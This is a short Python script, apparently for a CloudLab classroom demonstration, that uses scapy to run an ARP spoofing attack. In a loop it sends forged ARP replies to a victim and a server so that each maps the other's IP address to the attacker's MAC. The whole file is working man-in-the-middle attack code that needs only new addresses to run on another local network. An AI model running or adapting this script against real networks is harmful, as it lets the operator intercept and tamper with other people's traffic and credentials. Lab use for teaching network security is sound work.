from scapy.all import Ether, ARP, sendp
import time

INTERFACE = "eth1"

ATTACKER_MAC = "02:6a:45:9f:4b:ca"
VICTIM_MAC = "02:ed:33:92:e3:b3"
SERVER_MAC = "02:0c:5e:c3:d0:7a"

VICTIM_IP = "10.10.1.2"
SERVER_IP = "10.10.1.3"

print("Starting isolated CloudLab ARP spoofing demonstration.")
print("Press CTRL+C to stop.")

try:
    while True:
        # Tell victim that server IP belongs to attacker
        victim_packet = (
            Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
            ARP(
                op=2,
                hwsrc=ATTACKER_MAC,
                psrc=SERVER_IP,
                hwdst=VICTIM_MAC,
                pdst=VICTIM_IP
            )
        )

        # Tell server that victim IP belongs to attacker
        server_packet = (
            Ether(src=ATTACKER_MAC, dst=SERVER_MAC) /
            ARP(
                op=2,
                hwsrc=ATTACKER_MAC,
                psrc=VICTIM_IP,
                hwdst=SERVER_MAC,
                pdst=SERVER_IP
            )
        )

        sendp(victim_packet, iface=INTERFACE, verbose=False)
        sendp(server_packet, iface=INTERFACE, verbose=False)

        print("Sent forged ARP replies to victim and server.")
        time.sleep(2)

except KeyboardInterrupt:
    print("\nDemonstration stopped.")
